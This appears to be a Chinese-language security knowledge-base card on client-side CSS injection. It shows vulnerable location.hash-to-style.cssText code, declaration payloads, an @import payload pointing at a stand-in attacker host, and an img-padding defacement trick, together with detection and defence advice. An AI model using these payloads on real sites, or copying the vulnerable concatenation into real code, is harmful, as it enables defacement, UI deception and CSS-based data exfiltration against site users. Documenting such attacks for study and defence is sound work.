---
id: web-generic-xs-leaks-css-injection-csstext-hash-import
title: 客户端 CSS 注入：location.hash 拼入 element.style.cssText 无转义，注入任意 CSS 声明覆盖样式；在 <style>/样式表上下文还可 @import 任意外部样式表；HTML 注入下用 img style=padding 覆盖全屏
type: scenario
domain: web
path: web/generic/xs-leaks
technique: client-side-css-injection-csstext-hash-import
tags:
- css-injection
- css
- style
- csstext
- location-hash
- import
- client-side
- defacement
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1414
  verified_at: '2026-12-20T08:38:20+08:00'
  notes: 已对照原文与 5 张图片核对：style.cssText 拼接代码、#red; padding/font-size/background 声明载荷、img style=padding 覆盖全屏写法、缓解建议均与原文一致；原文把 @import 载荷配在 cssText 例子上的疏漏，卡片已按 CSS 语法纠正并区分 <style>/样式表上下文（confidence=medium）；原文 CSS 注入部分无实测截图，卡片已注明。
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-injection-csstext-hash-import/
draft: false
kb_aliases:
- CSS 注入
- CSS Injection
- style.cssText 注入
- location.hash CSS 注入
- '@import 外部样式表注入'
- 页面丑化 CSS
- style 属性放大图片覆盖全屏
---

## 一句话结论

当页面把可控输入（如 `location.hash.slice(1)`）未经转义拼进 CSS 上下文——`element.style.cssText = "color: " + location.hash.slice(1)`、元素的 `style` 属性或 `<style>` 块——攻击者用分号追加任意 CSS 声明（`#red; padding:1000px; font-size:70px; background-color:#000000`）即可改变/覆盖页面样式；在 `<style>` 块或样式表上下文还可 `@import "https://attacker/x.css"` 加载任意外部样式表；配合 HTML 注入给 `<img>` 加 `style="padding:1000px"` 并放大图片即可覆盖整页做丑化攻击。

## 原理

- **CSS 注入的本质**：CSS 是描述页面样式（设计、布局、响应式变化）的语言；只要不可信输入落入 CSS 解析上下文（分号/花括号没有被转义），就能改写样式规则或声明列表。原文把 CSS 注入归入四类「客户端注入」之一（另三类为 HTML 注入、客户端 URL 重定向、DOM XSS）。
- **内联 style / `style.cssText` 拼接**：示例页面 `document.getElementById("input").style.cssText = "color: " + location.hash.slice(1);`，正常访问 `#red` 时渲染为 `color: red`；攻击者把 hash 扩成 `#red; padding:1000px; font-size:70px; background-color:#000000`，拼接结果 `color: red; padding:1000px; font-size:70px; background-color:#000000` 是合法声明列表，分号后的声明全部生效——目标元素被改样式、放大、加背景，页面可被丑化或做成 UI 欺骗覆盖层。
- **`@import` 加载外部样式表**：CSS 允许在样式表里 `@import "https://externalsource/navigation.css"`。当注入点是 `<style>` 块或外部 CSS（样式表上下文）时，用 `}`/`;` 闭合原规则后再 `@import` 即可让页面从任意外部源加载攻击者样式表（整站重绘，或作为 CSS 选择器外带链的入口）。
- **原文的一处疏漏（卡片纠正）**：原文把 `@import` 载荷直接配在 `element.style.cssText` 例子上；而按 CSS 语法，`style`/`cssText` 的值是「声明列表」，at-rule（`@import`）不是合法声明、会被浏览器丢弃。因此 `@import` 变体需要落在 `<style>` 块/样式表上下文，`cssText` 内联场景只保证追加声明生效（原文未区分 CSS 块与内联样式）。
- **与 HTML 注入结合放大效果**：原文指出若存在 HTML 注入，可直接写 `<img style="padding:1000px;" width="500px;" height="500px;" src="OUR-IMAGE-URL">`——大 padding 把图片撑大铺满屏幕（原文称 2MP 及以上的图可配合 CSS 注入完成丑化），达到整页覆盖。
- **为什么单独成卡**：CSS 注入本身不是 JS 执行（不是 XSS），但能改页面呈现、加载外部样式表；在只有 CSS 上下文注入点、HTML 已转义而样式可注入、或 HTML 注入 + script 被 CSP 禁用的场合，是有效的客户端攻击面。
- **原文缓解要点**：把用户输入嵌入 CSS 块前做严格转义；考虑用白名单避免加载任意样式表；另列响应头/页面加固（`X-Frame-Options: deny`、`X-Content-Type-Options: nosniff`、现代 doctype）。

## 触发条件

- 页面存在 CSS 上下文注入点：JS 把 `location.hash`/`location.search` 等可控值拼进 `element.style.cssText`、`style` 属性、`<style>` 块，或应用从用户提供的 URL 导入样式表 / 把输入嵌进 CSS 块未转义。
- 输入未做 CSS 转义/白名单（分号、花括号、`@import`、`url(` 等未被处理）。
- 受害者打开构造的 URL（如 `https://target/#...`）即触发，无需服务端参与；hash 不发给服务器，服务端过滤无效。

## 利用步骤

1. 审 JS 中 `style.cssText =`、`setAttribute('style', …)`、把 location.hash/search 拼进 `<style>` 的代码，定位 CSS 上下文注入点。
2. 判断上下文：inline style/`cssText`（声明列表）→ 只能追加声明；`<style>` 块或样式表 → 可闭合原规则写新规则、可 `@import`。
3. 构造 payload：
   - 追加声明（原文）：`#red; padding:1000px; font-size:70px; background-color:#000000`
   - 全屏覆盖层：`#red; position:fixed; top:0; left:0; width:100vw; height:100vh; background:#000`
   - `<style>`/样式表上下文：`#red; } @import "https://attacker.example/x.css"; /*`
4. 有 HTML 注入时用 `<img style="padding:1000px;" width="500px;" height="500px" src="ATTACKER_IMAGE_URL">` 铺满页面做丑化。
5. 进一步的 CSS 外带利用（属性选择器、@import 长轮询等）接关联卡。

## PoC

```html
<a id="input">Click me</a>
<script>
if (location.hash.slice(1)) {
  document.getElementById("input").style.cssText = "color: " + location.hash.slice(1);
}
</script>
```

```text
# 正常：https://www.url/#red  →  color: red
# 注入声明（原文载荷）：
https://www.url/#red; padding:1000px; font-size:70px; background-color:#000000
# 拼接结果：color: red; padding:1000px; font-size:70px; background-color:#000000 → 全部生效

# 原文给出的 @import 载荷（须落在 <style> 块/样式表上下文；inline cssText 中会被当非法 at-rule 丢弃）：
https://www.url/#red; @import "https://externalsource/navigation.css"
```

```html
<!-- HTML 注入 + CSS 放大元素覆盖全屏（丑化） -->
<img style="padding:1000px;" width="500px;" height="500px;" src="OUR-IMAGE-URL">
```

## 变体与关联

- CSS 外带链（本卡是注入点，外带是后续利用）：`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`、`[[web-generic-xs-leaks-css-import-recursion-sequential-exfil]]`、`[[web-generic-xs-leaks-css-custom-property-var-fallback-exfil]]`、`[[web-generic-xs-leaks-css-unicode-range-charset-exfil]]`。
- `@import` 过滤绕过：`[[web-generic-xss-lxml-html-clean-css-unicode-escape-import]]`（`@\69mport` 绕过清理器）。
- 客户端注入其他类型：HTML 注入与 DOM XSS 基础见 `[[web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks]]`；客户端跳转见 `[[web-generic-open-redirect-hash-concat-window-location]]`。
- 变体：源可以是 `location.hash`、`location.search`、`document.referrer`、localStorage 等任意可控值；`<style>` 注入时用 `}` 闭合原规则；可用 `@font-face src:url(...)`、`background:url(...)` 触发跨域请求做盲外带；可注入 `position:fixed` 遮罩做点击劫持式 UI 覆盖。
- 边界：数值类属性会被浏览器按 CSS 语法丢弃无效值；CSP `style-src` 限制内联/外部样式表可缓解（但内联 style 属性受 `style-src-attr`/`unsafe-inline` 影响）。

## 检测与防御

- 检测：审计把可控输入拼接进 style/cssText/`<style>` 的代码路径；浏览器端/扩展侧监控异常 `@import`、外域 CSS 加载与 style.cssText 被 hash 驱动；URL 的 hash/参数带 `;`、`@import`、`url(`、`{`、`}` 等 CSS 语法特征（hash 不发服务器，服务端 WAF 覆盖不到）。
- 防御：不要把用户输入拼接进 CSS——动态样式用 `element.style.setProperty(name, value)` 且对 name/value 做白名单/数值校验，或把值放进 `data-*` 属性用固定 CSS 选取；`<style>` 上下文拒绝 `@import` 与任意外部 URL（或 CSP `style-src` 白名单）；对输入做 CSS 转义（HTML 实体编码不适用于 CSS 上下文）；原文建议再加 `X-Frame-Options: deny`、`X-Content-Type-Options: nosniff`、现代 doctype 等页面加固。
- 说明：原文为客户端注入入门综述，CSS 注入部分只给代码示例、未附实测截图；本卡已按 CSS 语法纠正 `@import` 与 `cssText` 的搭配，confidence 取 medium。
